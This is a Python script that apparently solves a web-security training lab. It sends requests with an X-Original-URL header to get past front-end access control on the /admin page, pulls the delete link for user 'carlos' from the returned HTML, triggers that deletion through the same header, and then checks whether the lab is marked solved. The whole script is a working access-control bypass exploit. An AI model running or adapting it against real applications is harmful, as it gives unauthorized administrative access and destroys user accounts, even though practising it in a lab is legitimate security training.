import requests
from urllib.parse import urljoin
from urllib.parse import urlsplit
from bs4 import BeautifulSoup

session = requests.Session()

base_url = input("Enter lab URL: ")
# base_url = "https://0ace009304487b5f803b6ddd00b3002f.web-security-academy.net"

print("=" * 60)
print("Accessing /admin endpoint using X-Original-URL header")
response = session.get(base_url, headers={"X-Original-URL": "/admin"})
print(f"Status Code: {response.status_code}")
print("=" * 60)

soup = BeautifulSoup(response.text, "html.parser")

link = soup.find(
    "a",
    href=lambda href: href and "username=carlos" in href
)

print("Getting carlos delete link: ")

if link:
    carlos_delete_link = link["href"]
    print(carlos_delete_link)

print("=" * 60)

parsed = urlsplit(carlos_delete_link)
path = parsed.path
query_string = "?" + parsed.query

# print("path:", path)
# print("query_string:", query_string)

# path = carlos_delete_link.split("?")[0]
# query_string = carlos_delete_link.split("?")[1]

response = session.get(urljoin(base_url, query_string), headers={"X-Original-URL": f"{path}"})

response = session.get(base_url, headers={"X-Original-URL": "/admin"})

if "User deleted" in response.text:
    print("[+] User deleted successfully")
else:
    print("[-] User deletion failed")

response = session.get(base_url)
# print(response.text)
print("=" * 60)
if "Congratulations" in response.text:
    print("[+] Lab Solved!")
else:
    print("[!] Lab Not Solved")
print("=" * 60)